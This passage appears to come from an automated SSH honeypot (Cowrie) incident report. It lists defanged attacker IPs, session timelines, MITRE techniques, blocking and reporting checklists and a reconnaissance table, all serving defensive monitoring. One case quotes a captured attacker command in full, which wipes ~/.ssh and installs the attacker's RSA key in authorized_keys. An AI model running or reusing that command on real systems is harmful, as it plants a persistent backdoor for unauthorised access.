| `2026-12-05 06:02:15` | `cowrie.log.closed` |
| `2026-12-05 06:02:15` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `209.99.190[.]186` to AbuseIPDB if not already reported
- [ ] Block `209.99.190[.]186` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bddbb626d9a6

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-05 06:03 |
| **Last Seen** | 2026-12-05 06:03 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:03:22` | `cowrie.session.connect` |
| `2026-12-05 06:03:22` | `cowrie.client.version` |
| `2026-12-05 06:03:22` | `cowrie.client.kex` |
| `2026-12-05 06:03:23` | `cowrie.login.success` |
| `2026-12-05 06:03:23` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:03:23` | `cowrie.direct-tcpip.ja4` |
| `2026-12-05 06:03:23` | `cowrie.direct-tcpip.data` |
| `2026-12-05 06:03:23` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ce1514be005d

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-05 06:04 |
| **Last Seen** | 2026-12-05 06:04 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:04:55` | `cowrie.session.connect` |
| `2026-12-05 06:04:55` | `cowrie.client.version` |
| `2026-12-05 06:04:55` | `cowrie.client.kex` |
| `2026-12-05 06:04:56` | `cowrie.login.success` |
| `2026-12-05 06:04:56` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:04:56` | `cowrie.direct-tcpip.ja4` |
| `2026-12-05 06:04:56` | `cowrie.direct-tcpip.data` |
| `2026-12-05 06:04:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f365890395e2

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]115` |
| **First Seen** | 2026-12-05 06:11 |
| **Last Seen** | 2026-12-05 06:11 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:11:13` | `cowrie.session.connect` |
| `2026-12-05 06:11:14` | `cowrie.client.version` |
| `2026-12-05 06:11:14` | `cowrie.client.kex` |
| `2026-12-05 06:11:15` | `cowrie.login.success` |
| `2026-12-05 06:11:15` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:11:15` | `cowrie.direct-tcpip.data` |
| `2026-12-05 06:11:15` | `cowrie.direct-tcpip.request` |
| `2026-12-05 06:11:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]115` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]115` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-997525c15053

| Field | Detail |
|---|---|
| **Source IP** | `35.210.47[.]20` |
| **First Seen** | 2026-12-05 06:48 |
| **Last Seen** | 2026-12-05 06:48 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 06:48:11` | `cowrie.session.connect` |
| `2026-12-05 06:48:11` | `cowrie.login.success` |
| `2026-12-05 06:48:12` | `cowrie.session.params` |
| `2026-12-05 06:48:12` | `cowrie.command.input` |
| `2026-12-05 06:48:12` | `cowrie.command.input` |
| `2026-12-05 06:48:12` | `cowrie.command.failed` |
| `2026-12-05 06:48:12` | `cowrie.command.input` |
| `2026-12-05 06:48:12` | `cowrie.command.failed` |
| `2026-12-05 06:48:12` | `cowrie.command.input` |
| `2026-12-05 06:48:12` | `cowrie.log.closed` |
| `2026-12-05 06:48:12` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.47[.]20` to AbuseIPDB if not already reported
- [ ] Block `35.210.47[.]20` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-678b2488a9ea

| Field | Detail |
|---|---|
| **Source IP** | `35.210.19[.]131` |
| **First Seen** | 2026-12-05 07:02 |
| **Last Seen** | 2026-12-05 07:02 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 07:02:40` | `cowrie.session.connect` |
| `2026-12-05 07:02:40` | `cowrie.login.success` |
| `2026-12-05 07:02:41` | `cowrie.session.params` |
| `2026-12-05 07:02:41` | `cowrie.command.input` |
| `2026-12-05 07:02:41` | `cowrie.command.input` |
| `2026-12-05 07:02:41` | `cowrie.command.failed` |
| `2026-12-05 07:02:41` | `cowrie.command.input` |
| `2026-12-05 07:02:41` | `cowrie.command.failed` |
| `2026-12-05 07:02:41` | `cowrie.command.input` |
| `2026-12-05 07:02:41` | `cowrie.log.closed` |
| `2026-12-05 07:02:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.19[.]131` to AbuseIPDB if not already reported
- [ ] Block `35.210.19[.]131` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-75bc0238b211

| Field | Detail |
|---|---|
| **Source IP** | `13.90.206[.]6` |
| **First Seen** | 2026-12-05 07:11 |
| **Last Seen** | 2026-12-05 07:11 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 07:11:00` | `cowrie.session.connect` |
| `2026-12-05 07:11:00` | `cowrie.client.version` |
| `2026-12-05 07:11:00` | `cowrie.client.kex` |
| `2026-12-05 07:11:00` | `cowrie.login.success` |
| `2026-12-05 07:11:00` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `13.90.206[.]6` to AbuseIPDB if not already reported
- [ ] Block `13.90.206[.]6` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4c66bc3ef020

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-05 07:11 |
| **Last Seen** | 2026-12-05 07:11 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 07:11:29` | `cowrie.session.connect` |
| `2026-12-05 07:11:29` | `cowrie.client.version` |
| `2026-12-05 07:11:29` | `cowrie.client.kex` |
| `2026-12-05 07:11:29` | `cowrie.login.success` |
| `2026-12-05 07:11:29` | `cowrie.direct-tcpip.request` |
| `2026-12-05 07:11:29` | `cowrie.direct-tcpip.data` |
| `2026-12-05 07:11:29` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-47984c4e6f07

| Field | Detail |
|---|---|
| **Source IP** | `192.255.209[.]14` |
| **First Seen** | 2026-12-05 07:11 |
| **Last Seen** | 2026-12-05 07:11 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 07:11:52` | `cowrie.session.connect` |
| `2026-12-05 07:11:52` | `cowrie.client.version` |
| `2026-12-05 07:11:52` | `cowrie.client.kex` |
| `2026-12-05 07:11:52` | `cowrie.login.success` |
| `2026-12-05 07:11:52` | `cowrie.direct-tcpip.request` |
| `2026-12-05 07:11:52` | `cowrie.direct-tcpip.ja4` |
| `2026-12-05 07:11:52` | `cowrie.direct-tcpip.data` |
| `2026-12-05 07:11:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `192.255.209[.]14` to AbuseIPDB if not already reported
- [ ] Block `192.255.209[.]14` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8ce4f52f5b08

| Field | Detail |
|---|---|
| **Source IP** | `172.191.94[.]172` |
| **First Seen** | 2026-12-05 07:14 |
| **Last Seen** | 2026-12-05 07:14 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-05 07:14:54` | `cowrie.session.connect` |
| `2026-12-05 07:14:54` | `cowrie.client.version` |
| `2026-12-05 07:14:54` | `cowrie.client.kex` |
| `2026-12-05 07:14:54` | `cowrie.login.success` |
| `2026-12-05 07:14:54` | `cowrie.session.params` |
| `2026-12-05 07:14:54` | `cowrie.command.input` |
| `2026-12-05 07:14:54` | `cowrie.command.failed` |
| `2026-12-05 07:14:54` | `cowrie.log.closed` |
| `2026-12-05 07:14:55` | `cowrie.session.params` |
| `2026-12-05 07:14:55` | `cowrie.command.input` |
| `2026-12-05 07:14:55` | `cowrie.session.file_download` |
| `2026-12-05 07:14:55` | `cowrie.log.closed` |
| `2026-12-05 07:14:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.191.94[.]172` to AbuseIPDB if not already reported
- [ ] Block `172.191.94[.]172` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (261) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-e8058b31a194 | HIGH | `172.191.94[.]172` | 2026-12-05 07:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bbd5041ab2c8 | HIGH | `35.210.160[.]81` | 2026-12-05 07:23 | Y | 3 | 0 | `T1078` |
| IR-269a7fe28199 | HIGH | `35.210.99[.]213` | 2026-12-05 07:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-098415324927 | HIGH | `172.236.228[.]220` | 2026-12-05 07:34 | Y | 3 | 0 | `T1078` |
| IR-3ec0447c2f68 | HIGH | `195.178.110[.]217` | 2026-12-05 07:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e566e39a650c | HIGH | `195.178.110[.]217` | 2026-12-05 07:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-de121c257017 | HIGH | `195.178.110[.]217` | 2026-12-05 07:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0fb4dd6e14f9 | HIGH | `195.178.110[.]217` | 2026-12-05 07:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-35ec3aa47f98 | HIGH | `195.178.110[.]217` | 2026-12-05 07:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cb08e6c7af18 | HIGH | `195.178.110[.]217` | 2026-12-05 07:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e969c16cb18e | HIGH | `195.178.110[.]217` | 2026-12-05 07:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1bcf6dd1bd80 | HIGH | `195.178.110[.]217` | 2026-12-05 07:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0253a563e19b | HIGH | `195.178.110[.]217` | 2026-12-05 07:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8bb55d31f561 | HIGH | `195.178.110[.]217` | 2026-12-05 07:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-96ddec8075c8 | HIGH | `195.178.110[.]217` | 2026-12-05 07:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c3b96572162a | HIGH | `195.178.110[.]217` | 2026-12-05 07:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-231719fa8ebb | HIGH | `195.178.110[.]217` | 2026-12-05 07:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5be043cb3efe | HIGH | `195.178.110[.]217` | 2026-12-05 07:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-28d06f9f32a5 | HIGH | `195.178.110[.]217` | 2026-12-05 07:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-23ce40c4153e | HIGH | `195.178.110[.]217` | 2026-12-05 07:54 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1e4376c081ff | HIGH | `195.178.110[.]217` | 2026-12-05 07:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-172fe3a178aa | HIGH | `195.178.110[.]217` | 2026-12-05 07:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2f61e00c10ed | HIGH | `195.178.110[.]217` | 2026-12-05 07:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a93ae830ac95 | HIGH | `195.178.110[.]217` | 2026-12-05 07:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-38b90cac867e | HIGH | `209.99.190[.]186` | 2026-12-05 08:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-5ee0e4502447 | HIGH | `195.178.110[.]217` | 2026-12-05 08:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b8486ed0ec78 | HIGH | `195.178.110[.]217` | 2026-12-05 08:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d37a86841039 | HIGH | `195.178.110[.]217` | 2026-12-05 08:02 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8b311a94f0b7 | HIGH | `138.226.239[.]234` | 2026-12-05 08:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1821d112c554 | HIGH | `195.178.110[.]217` | 2026-12-05 08:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-77dbd70f5fdd | HIGH | `195.178.110[.]217` | 2026-12-05 08:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-be6c1c94f31a | HIGH | `177.130.250[.]31` | 2026-12-05 08:05 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-5507ef48ccfb | HIGH | `195.178.110[.]217` | 2026-12-05 08:05 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bc37223c0fb4 | HIGH | `80.94.95[.]115` | 2026-12-05 08:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-294f911bf5ca | HIGH | `195.178.110[.]217` | 2026-12-05 08:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-02bb1f8fbff6 | HIGH | `138.226.239[.]233` | 2026-12-05 08:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3209213dee03 | HIGH | `80.94.95[.]118` | 2026-12-05 08:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ff3175a606ff | HIGH | `2.57.122[.]168` | 2026-12-05 08:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-caa9328086e1 | HIGH | `195.178.110[.]217` | 2026-12-05 08:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f02664d4274a | HIGH | `195.178.110[.]217` | 2026-12-05 08:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-17df8a66343e | HIGH | `77.90.185[.]29` | 2026-12-05 08:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-eaafa8388935 | HIGH | `43.128.232[.]117` | 2026-12-05 08:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-da6a1524c954 | HIGH | `2.57.122[.]168` | 2026-12-05 08:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d80bc5412c45 | HIGH | `195.178.110[.]217` | 2026-12-05 08:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3a08873df3de | HIGH | `195.178.110[.]217` | 2026-12-05 08:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bc329e3ca4bb | HIGH | `2.57.122[.]168` | 2026-12-05 08:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-72ea408ebb0e | HIGH | `195.178.110[.]217` | 2026-12-05 08:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e749a2530f4d | HIGH | `195.178.110[.]217` | 2026-12-05 08:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-476978b182ca | HIGH | `2.57.122[.]168` | 2026-12-05 08:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-10cf5328862f | HIGH | `195.178.110[.]217` | 2026-12-05 08:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d579700fe244 | HIGH | `195.178.110[.]217` | 2026-12-05 08:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e2c800faad7c | HIGH | `2.57.122[.]168` | 2026-12-05 08:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-da2aff303150 | HIGH | `195.178.110[.]217` | 2026-12-05 08:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b8589fc5a223 | HIGH | `195.178.110[.]217` | 2026-12-05 08:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-921c84a2848f | HIGH | `2.57.122[.]168` | 2026-12-05 08:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ecbb22c7c3d4 | HIGH | `195.178.110[.]217` | 2026-12-05 08:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8cd0efefeebe | HIGH | `195.178.110[.]217` | 2026-12-05 08:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a0895405c1ec | HIGH | `195.178.110[.]217` | 2026-12-05 08:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fb66dc8ca9fb | HIGH | `195.178.110[.]217` | 2026-12-05 08:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-496ed9c61a7a | HIGH | `176.53.159[.]196` | 2026-12-05 08:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b0a853bf2c42 | HIGH | `2.57.122[.]168` | 2026-12-05 08:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-278ba613fce9 | HIGH | `195.178.110[.]217` | 2026-12-05 08:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a29d912c9d84 | HIGH | `195.178.110[.]217` | 2026-12-05 08:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-549c32ec0f1b | HIGH | `2.57.122[.]168` | 2026-12-05 08:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5b59b696d303 | HIGH | `195.178.110[.]217` | 2026-12-05 08:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bcc98072acd9 | HIGH | `201.76.120[.]30` | 2026-12-05 08:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0eeab548a51d | HIGH | `195.178.110[.]217` | 2026-12-05 08:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a02c431ecf92 | HIGH | `80.94.95[.]116` | 2026-12-05 08:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-13bdf92a3016 | HIGH | `2.57.122[.]168` | 2026-12-05 08:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-beaf2c7529dc | HIGH | `195.178.110[.]217` | 2026-12-05 08:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-687171c31205 | HIGH | `195.178.110[.]217` | 2026-12-05 08:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-59cfcb22ae36 | HIGH | `45.198.224[.]192` | 2026-12-05 08:30 | Y | 2 | 0 | `T1078` |
| IR-0366b72c42b5 | HIGH | `195.178.110[.]217` | 2026-12-05 08:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a59a78f2a2d6 | HIGH | `2.57.122[.]168` | 2026-12-05 08:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0db98d49d254 | HIGH | `121.184.144[.]232` | 2026-12-05 08:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-56753a78cebc | HIGH | `195.178.110[.]217` | 2026-12-05 08:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-106eea5a98bd | HIGH | `110.227.221[.]101` | 2026-12-05 08:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c30cdb9411ab | HIGH | `195.178.110[.]217` | 2026-12-05 08:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-982de955c108 | HIGH | `2.57.122[.]168` | 2026-12-05 08:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d059dc2ddfc5 | HIGH | `195.178.110[.]217` | 2026-12-05 08:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7dece06fa1d8 | HIGH | `195.178.110[.]217` | 2026-12-05 08:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d711edf181b7 | HIGH | `2.57.122[.]168` | 2026-12-05 08:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-112fe254969e | HIGH | `195.178.110[.]217` | 2026-12-05 08:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-498e1367c85b | HIGH | `195.178.110[.]217` | 2026-12-05 08:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-693fdcb55731 | HIGH | `2.57.122[.]168` | 2026-12-05 08:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1ab02fcfe78d | HIGH | `195.178.110[.]217` | 2026-12-05 08:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5cf5f2fbd2c4 | HIGH | `111.48.160[.]201` | 2026-12-05 08:39 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-211ae705a315 | HIGH | `111.48.160[.]201` | 2026-12-05 08:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-aa73307d79cf | HIGH | `195.178.110[.]217` | 2026-12-05 08:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3f171d7b010f | HIGH | `165.154.24[.]203` | 2026-12-05 08:40 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-ec09eba89a26 | HIGH | `165.154.24[.]203` | 2026-12-05 08:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bc1e8e14ff61 | HIGH | `195.178.110[.]217` | 2026-12-05 08:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0ec9c11938ed | HIGH | `2.57.122[.]168` | 2026-12-05 08:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fd5999aa26dd | HIGH | `195.178.110[.]217` | 2026-12-05 08:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f967d070dffe | HIGH | `195.178.110[.]217` | 2026-12-05 08:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-035be15a5f76 | HIGH | `2.57.122[.]168` | 2026-12-05 08:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d17951c1b07c | HIGH | `195.178.110[.]217` | 2026-12-05 08:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-171dad1345a4 | HIGH | `195.178.110[.]217` | 2026-12-05 08:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a660ce689c15 | HIGH | `2.57.122[.]168` | 2026-12-05 08:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-88041cd900d4 | HIGH | `195.178.110[.]217` | 2026-12-05 08:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
_… 161 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `70.32.86[.]195` | **4** | 2026-12-05 04:58 | 2026-12-05 10:04 | 6m | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | **3** | 2026-12-05 09:46 | 2026-12-05 12:04 | 3m | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | **2** | 2026-12-05 16:38 | 2026-12-05 18:31 | 1m | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]217` | **2** | 2026-12-05 07:44 | 2026-12-05 08:08 | 0m | 2 | `T1110.001 · T1592` | 🟢 LOW |
| `2.57.122[.]168` | **2** | 2026-12-05 07:46 | 2026-12-05 08:21 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-05 12:13 | 2026-12-05 14:02 | 4m | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-05 16:14 | 2026-12-05 18:04 | 2m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | **2** | 2026-12-05 15:01 | 2026-12-05 16:39 | 0m | 0 | `T1592` | 🟢 LOW |
| `80.94.92[.]55` | **2** | 2026-12-05 17:49 | 2026-12-05 18:05 | 0m | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]50` | **2** | 2026-12-05 13:31 | 2026-12-05 14:00 | 0m | 0 | `T1592` | 🟢 LOW |
| `102.213.251[.]179` | 1 | 2026-12-05 17:56 | 2026-12-05 17:57 | 8s | 0 | `T1592` | 🟢 LOW |
| `103.116.52[.]78` | 1 | 2026-12-05 15:07 | 2026-12-05 15:08 | 30s | 0 | `T1592` | 🟢 LOW |
| `103.243.27[.]155` | 1 | 2026-12-05 11:01 | 2026-12-05 11:01 | 0s | 0 | `T1592` | 🟢 LOW |
